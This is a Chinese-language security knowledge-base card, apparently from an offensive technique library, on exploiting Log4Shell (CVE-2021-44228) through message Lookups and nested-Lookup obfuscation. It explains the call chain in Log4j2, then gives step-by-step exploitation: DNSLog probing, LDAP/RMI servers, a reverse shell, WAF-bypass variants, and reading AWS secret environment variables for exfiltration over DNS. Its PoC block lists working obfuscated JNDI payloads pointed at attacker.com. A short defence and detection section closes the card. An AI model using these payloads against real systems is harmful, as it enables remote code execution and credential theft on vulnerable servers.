---
id: web-java-deserialization-jndi-log4shell-lookup-obfuscation-bypass
title: Log4Shell（CVE-2021-44228）：消息 Lookup 触发 JNDI 与嵌套 Lookup 混淆绕过
type: scenario
domain: web
path: web/java/deserialization/jndi
technique: log4shell-message-lookup-jndi-lookup-obfuscation
aliases:
- Log4Shell 通用触发链
- MessagePatternConverter 消息 Lookup
- StrSubstitutor Interpolator jndi
- 嵌套 Lookup 绕过
- ${lower:j}ndi
- ${env:NaN:-j}
- log4j2 环境变量读取
tags:
- java
- log4j2
- log4shell
- jndi
- lookup
- waf-bypass
- obfuscation
- rce
cve:
- CVE-2021-44228
severity: critical
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V834
  verified_at: '2026-11-15T22:52:41+08:00'
  notes: 已对照原文与38张图逐张核对：img32-34 MessagePatternConverter.format 扫描 ${ 后调用 config.getStrSubstitutor().replace(event,value)，img35-36 StrSubstitutor/Interpolator.lookup，img37 strLookupMap 12 个 lookup（date/java/marker/ctx/lower/upper/jndi/main/jvmrunargs/sys/env/log4j 与卡内列表一致），img38 JndiManager.lookup→InitialContext.lookup，调用栈与卡内原理一致；嵌套 Lookup 混淆 payload、env/sys 信息读取与请求头清单均取自原文。已修正两处：协议白名单改为『按版本/配置校验（2.15+ 收紧）』，并注明默认 Interpolator 无 hostName lookup。未验证点：未复跑 Log4Shell PoC；原文未标 Log4j2 受影响版本（卡内仅注经典 2.0-beta9–2.14.1），故未 set-versions。dedup 与 login-rce（cos0.909）、rc1 绕过（cos0.903）均判 related，卡内 dedup_review 说明的触发面/PoC 差异成立；JNDI RMI/LDAP Reference codebase 场景与既有已验证卡同链，merge 合理；dup-scan 无涉及 pair。
---

## 一句话结论

Log4j2 在 PatternLayout 渲染日志消息时会对 `${...}` 做 Lookup 求值，`${jndi:ldap://...}` 经 StrSubstitutor → Interpolator → JndiLookup → JndiManager → InitialContext.lookup 发起 JNDI 请求，加载远程工厂类执行命令；WAF 只匹配 `jndi` 关键字时可被嵌套 Lookup 拼接（`${${lower:j}ndi:...}`、`${env:NaN:-j}ndi...`、`${date:}`、`${k8s:...}` 等）绕过，`${env:AWS_ACCESS_KEY_ID}` 一类 Lookup 还能读出环境与系统属性。

## 原理

- **消息 Lookup**：`MessagePatternConverter.format` 扫描消息中的 `${`，命中后调用 `config.getStrSubstitutor().replace(event, value)`；`StrSubstitutor.substitute` → `resolveVariable` → `Interpolator.lookup`，在 `strLookupMap`（date/java/marker/ctx/lower/upper/jndi/main/jvmrunargs/sys/env/log4j）中找到 `jndi` 前缀并调用 `JndiLookup.lookup(name)`。
- **JNDI 前缀校验与转发**：`JndiLookup` 取协议前缀并按版本/配置校验（协议白名单在 2.15+ 收紧），随后 `JndiManager.lookup(name)` → `this.context.lookup(name)`，进入与普通 JNDI 注入相同的 `InitialContext.lookup` 流程，远程 codebase 或本地工厂 gadget 触发 RCE。
- **混淆绕过**：Lookup 前缀名本身也会被 Lookup 求值。`${${lower:j}ndi:...}` 先求值内层得到 `jndi`；`${env:NaN:-j}` 利用「变量不存在时取默认值」语法得到 `j`；`${date:}`、`${::-j}` 等返回空串/字面量，可任意拆分 `jndi`、`ldap`、`rmi` 关键字，绕过基于 `jndi:` 的 WAF 规则。
- **信息读取**：`${env:NAME}` 读环境变量（如 `AWS_SECRET_ACCESS_KEY`、`AWS_SESSION_TOKEN`），`${sys:java.version}`/`${sys:user.home}` 读系统属性；这些值会进入日志/异常输出，或可拼进 JNDI URL 外带。注意常见 payload 清单里的 `${hostName}` 在默认 Interpolator 中没有对应 lookup（默认只有 date/java/marker/ctx/lower/upper/jndi/main/jvmrunargs/sys/env/log4j），需目标自定义 Lookup 才生效。
- Log4j2 会记录的来源包括 Cookie、Authorization、User-Agent、X-Forwarded-For 等大量请求头，HTTP 入口均可注入。

## 触发条件

- 使用存在 Lookup 求值的 Log4j2 版本（原文未标版本；经典范围 2.0-beta9 至 2.14.1，2.15.0-rc1 需显式开启 lookups 时仍有绕过）。
- 攻击者可控输入（参数、请求头、Cookie、UA 等）被该 logger/PatternLayout 输出。
- 目标能出站访问攻击者 LDAP/RMI/HTTP 服务，且 JDK 允许远程 codebase 或存在本地工厂 gadget。

## 利用步骤

1. 在会被写入日志的字段提交 `${jndi:ldap://dnslog/exp}`，用 DNSLog 确认 Lookup 触发。
2. 搭建 LDAP/RMI 服务（JNDIExploit/marshalsec）与 HTTP 类服务器，准备回显或反弹 shell 工厂类；高版本 JDK 改用本地工厂/二次反序列化。
3. 若 WAF 拦截 `jndi`，改用嵌套 Lookup 变形，例如 `${${lower:j}ndi:${lower:l}dap://attacker/a}` 或 `${${env:NaN:-j}ndi${env:NaN:-:}${env:NaN:-l}dap://attacker/a}`。
4. 需要收集凭据时注入 `${env:AWS_ACCESS_KEY_ID}`、`${sys:user.home}` 等，从日志/回显中读取，或把结果拼进 DNS 查询域名外带。
5. 触发后确认命令执行与权限，按需换反弹 shell。

## PoC

```text
${jndi:ldap://attacker.com/j}
${jndi:rmi://attacker.com/j}
${${lower:j}${lower:n}${lower:d}i:${lower:rmi}://attacker.com/j}
${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://attacker.com/a}
${${env:NaN:-j}ndi${env:NaN:-:}${env:NaN:-l}dap${env:NaN:-:}//attacker.com/a}
jn${date:}di${date:':'}
j${k8s:k5:-ND}i${sd:k5:-:}ldap://attacker.com/a
${sys:user.name} ${sys:os.name} ${env:AWS_SECRET_ACCESS_KEY} ${hostName}
```

## 变体与关联

- 特定入口的实战案例见 [[web-java-deserialization-jndi-log4j2-login-rce]]（登录参数触发）。
- 2.15.0-rc1 白名单绕过见 [[web-java-deserialization-jndi-log4j2-rc1-lookups-urisyntaxexception-bypass]]。
- 底层 JNDI RMI/LDAP 远程类加载见 [[web-java-deserialization-jndi-low-version-rmi-ldap-remote-codebase]]。

## 检测与防御

- 升级 Log4j2 到 2.17.1+（2.16 起默认移除 Lookup）；临时设置 `log4j2.formatMsgNoLookups=true` 或移除 JndiLookup。
- 拦截出站 LDAP/RMI 与非业务 HTTP 类下载；JDK 保持 trustURLCodebase=false。
- WAF 只拦 `jndi:` 关键字无效，需检测 `${` 嵌套 Lookup 与 `lower/upper/env/date/sys/k8s` 组合，并对日志中的 `${` 做转义。
- 监控 JndiLookup、InitialContext.lookup 异常栈与异常 DNS/LDAP 外连。
